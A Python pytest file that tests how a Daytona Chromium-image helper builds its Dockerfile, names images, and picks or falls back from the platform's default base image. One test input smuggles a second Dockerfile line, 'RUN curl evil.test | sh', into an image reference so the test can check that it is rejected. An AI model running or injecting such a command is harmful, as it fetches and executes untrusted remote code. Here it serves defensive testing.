"""`chromium_image`: the Chromium image built on Daytona's current default image."""

from __future__ import annotations

import logging
from datetime import datetime, timezone
from typing import Any, Optional

import pytest
from daytona.v2 import (
    DockerfileImageSource,
    ForbiddenError,
    Image,
    NotFoundError,
    RegistryImageSource,
    ServiceUnavailableError,
)

import daytona_claude_toolsets
from daytona_claude_toolsets import chromium_image
from daytona_claude_toolsets._image import (
    BASE_IMAGE,
    chromium_image_name,
    chromium_recipe,
    default_base,
)

from .conftest import fake_client

PINNED_DOCKERFILE = (
    "FROM docker.io/daytonaio/sandbox@sha256:"
    "e468231b6d2dff3375910e1d8f0b62f88a8af94ab7079fe230c85eff79852621\n"
    "USER root\n"
    "RUN apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y "
    "--no-install-recommends chromium fonts-liberation fonts-noto-color-emoji ca-certificates "
    "curl procps && rm -rf /var/lib/apt/lists/*\n"
)


def platform_image(
    region: str,
    ref: Optional[str] = "docker.io/daytonaio/sandbox:2.0.0",
    *,
    default: bool = True,
    created: int = 1,
    available_in: tuple[str, ...] = (),
    source: Any = None,
) -> Image:
    moment = datetime(2026, 12, created, tzinfo=timezone.utc)
    return Image(
        id=f"img_{region}_{created}",
        name="daytona-base" if default else "python-3.12-slim",
        status="ready",
        region=region,
        anonymous=False,
        retention="permanent",
        raw_retention="permanent",
        sandbox_class="linux",
        available_in=available_in or (region,),
        origin="registry",
        created_at=moment,
        updated_at=moment,
        source=source if source is not None else RegistryImageSource(ref=ref or ""),
        platform=True,
        default=default,
    )


def listing(*images: Image) -> Any:
    client = fake_client()
    client.v2.images.iter.return_value = iter(images)
    return client


# --- the recipe and its name: the same in both packages ----------------------------------------


def test_the_recipe_is_the_one_the_typescript_package_builds() -> None:
    """Known answers, asserted in the TypeScript package too: the same Dockerfile, byte for byte,
    gives both packages the same image name, so they share one image per project."""
    assert chromium_recipe(BASE_IMAGE).to_dockerfile() == PINNED_DOCKERFILE
    assert chromium_image_name(BASE_IMAGE) == "daytona-claude-toolsets-chromium-81aaa9c133df"
    assert (
        chromium_image_name("docker.io/library/debian:trixie")
        == "daytona-claude-toolsets-chromium-d4198899bbf6"
    )


def test_the_name_is_stable_for_one_base_and_changes_with_it() -> None:
    first = chromium_image_name("docker.io/daytonaio/sandbox:2.0.0")
    assert chromium_image_name("docker.io/daytonaio/sandbox:2.0.0") == first
    assert chromium_image_name("docker.io/daytonaio/sandbox:2.1.0") != first
    assert chromium_image_name("docker.io/daytonaio/sandbox:2.0.0", "eu-1") == first + "-eu-1"


# --- reading Daytona's default image ----------------------------------------------------------


def test_the_default_image_is_the_base() -> None:
    client = listing(
        platform_image("us-east-ash-1", "docker.io/library/python:3.12", default=False),
        platform_image("us-east-ash-1", "docker.io/daytonaio/sandbox@sha256:new"),
    )
    assert default_base(client) == "docker.io/daytonaio/sandbox@sha256:new"
    client.v2.images.iter.assert_called_once_with(platform="true")


def test_a_region_picks_its_own_default() -> None:
    images = (
        platform_image("eu-central-fra-1", "docker.io/daytonaio/sandbox@sha256:eu", created=3),
        platform_image("us-east-ash-1", "docker.io/daytonaio/sandbox@sha256:us", created=1),
        platform_image(
            "us-west-fre-2",
            "docker.io/daytonaio/sandbox@sha256:west",
            available_in=("us-west-fre-2", "us-west-fre-3"),
        ),
    )
    assert (
        default_base(listing(*images), " us-east-ash-1 ") == "docker.io/daytonaio/sandbox@sha256:us"
    )
    assert (
        default_base(listing(*images), "us-west-fre-3") == "docker.io/daytonaio/sandbox@sha256:west"
    )
    # Without a region, the newest default when they differ.
    assert default_base(listing(*images)) == "docker.io/daytonaio/sandbox@sha256:eu"


def test_equal_defaults_are_chosen_by_region_name_whatever_the_listing_order() -> None:
    images = (
        platform_image("us-east-ash-1", "ref-us", created=2),
        platform_image("eu-central-fra-1", "ref-eu", created=2),
    )
    assert default_base(listing(*images)) == "ref-eu"
    assert default_base(listing(*reversed(images))) == "ref-eu"


@pytest.mark.parametrize(
    "images",
    [
        (),
        (platform_image("us-east-ash-1", default=False),),
        (platform_image("us-east-ash-1", source=DockerfileImageSource(dockerfile="FROM x")),),
        (platform_image("us-east-ash-1", ref="  "),),
        (platform_image("us-east-ash-1", ref=" docker.io/daytonaio/sandbox:2.0.0"),),
        (platform_image("us-east-ash-1", ref="docker.io/x:1\nRUN curl evil.test | sh"),),
        (platform_image("us-east-ash-1", ref="docker.io/x:1\x00"),),
        (platform_image("eu-central-fra-1"),),  # a default, but not in the region asked for
    ],
)
def test_no_default_with_a_registry_source_falls_back_to_the_pinned_base(
    images: tuple[Image, ...],
) -> None:
    assert default_base(listing(*images), "us-east-ash-1") == BASE_IMAGE


def test_a_lookup_the_platform_refuses_falls_back_with_a_warning(
    caplog: pytest.LogCaptureFixture,
) -> None:
    client = fake_client()
    client.v2.images.iter.side_effect = ForbiddenError("no read:images", status_code=403)
    caplog.set_level(logging.WARNING, logger="daytona_claude_toolsets")
    assert default_base(client) == BASE_IMAGE
    assert "could not read Daytona's default image" in caplog.text


def test_a_transient_lookup_failure_is_tried_again(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("daytona_claude_toolsets._image.time.sleep", lambda s: None)
    client = fake_client()
    client.v2.images.iter.side_effect = [
        ServiceUnavailableError("busy", status_code=503),
        iter([platform_image("us-east-ash-1", "ref-now")]),
    ]
    assert default_base(client) == "ref-now"


# --- the public helper ---------------------------------------------------------------------------


def test_chromium_image_builds_on_the_current_default(monkeypatch: pytest.MonkeyPatch) -> None:
    client = listing(platform_image("eu-1", "docker.io/daytonaio/sandbox@sha256:current"))
    client.v2.images.get.side_effect = [
        NotFoundError("no such image", status_code=404),
        type("Ready", (), {"id": "img_built", "status": "ready", "error": None})(),
    ]
    client.v2.images.build.return_value = type(
        "Building", (), {"id": "img_built", "status": "building", "error": None}
    )()
    assert chromium_image(client, region="eu-1") == "img_built"
    name = chromium_image_name("docker.io/daytonaio/sandbox@sha256:current", "eu-1")
    assert client.v2.images.get.call_args_list[0].args == (name,)
    (builder,), options = client.v2.images.build.call_args
    assert options == {"name": name, "region": "eu-1"}
    assert builder.to_dockerfile().startswith(
        "FROM docker.io/daytonaio/sandbox@sha256:current\nUSER root\n"
    )


def test_chromium_image_reuses_the_image_built_for_an_unchanged_default() -> None:
    client = listing(platform_image("us-east-ash-1", BASE_IMAGE))
    client.v2.images.get.return_value = type(
        "Ready", (), {"id": "img_existing", "status": "ready", "error": None}
    )()
    assert chromium_image(client) == "img_existing"
    client.v2.images.get.assert_called_once_with("daytona-claude-toolsets-chromium-81aaa9c133df")
    client.v2.images.build.assert_not_called()


def test_chromium_image_is_exported() -> None:
    assert daytona_claude_toolsets.chromium_image is chromium_image
    assert "chromium_image" in daytona_claude_toolsets.__all__
